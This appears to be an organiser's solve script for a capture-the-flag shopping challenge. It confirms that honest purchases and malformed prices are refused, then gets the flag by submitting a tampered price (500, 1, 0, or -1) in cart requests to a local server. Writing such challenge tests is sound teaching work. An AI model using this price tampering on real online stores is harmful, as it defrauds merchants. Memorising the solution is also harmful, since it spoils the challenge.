#!/usr/bin/env python3
"""Organiser solve script: python3 solve.py http://127.0.0.1:8008

Confirms the honest route fails, bad input is refused, and an edited price gets the flag.
"""
import http.cookiejar
import json
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8008"


def visitor():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def send(web, path, data=None):
    try:
        with web.open(base + path, data, timeout=30) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode()


def post(web, path, **body):
    return send(web, path, json.dumps(body).encode())


def buy(cart_price, paid_price):
    web = visitor()
    assert post(web, "/cart/add", product_id="hp-900", price=cart_price)[0] == 200
    status, reply = post(web, "/cart/checkout", product_id="hp-900", price=paid_price)
    flag = json.loads(reply).get("flag")
    assert not flag or flag in send(web, "/order")[1], "/order should show the flag too"
    return status, flag


for price in (24999, 501, 500.01):
    assert buy(24999, price) == (402, None), f"{price} should be more than the wallet holds"
print("24999, 501, 500.01     -> refused, wallet too small")

web = visitor()
assert post(web, "/cart/checkout", product_id="hp-900", price=1)[0] == 400, "an empty cart can't be bought"
post(web, "/cart/add", product_id="hp-900", price=24999)
for path in ("/cart/add", "/cart/checkout"):
    for bad in ("1", None, True, [], float("nan"), float("inf"), 10**400):
        assert post(web, path, product_id="hp-900", price=bad)[0] == 400, f"{path}: {bad!r} should be refused"
    assert post(web, path, product_id="hp-900")[0] == 400, "a missing price should be refused"
    assert post(web, path, product_id="nope", price=1)[0] == 404, "an unknown product should be refused"
assert "Order placed" not in send(web, "/order")[1], "no order should mean no flag"
print("bad input, no order    -> refused")

for price in (500, 499, 1, 0, -1):
    for label, cart_price in (("checkout", 24999), ("add", price)):
        status, flag = buy(cart_price, price)
        assert status == 200 and flag, f"{price} via {label}: flag not found"
        print(f"price {price:<4} via {label:<8} -> {flag}")
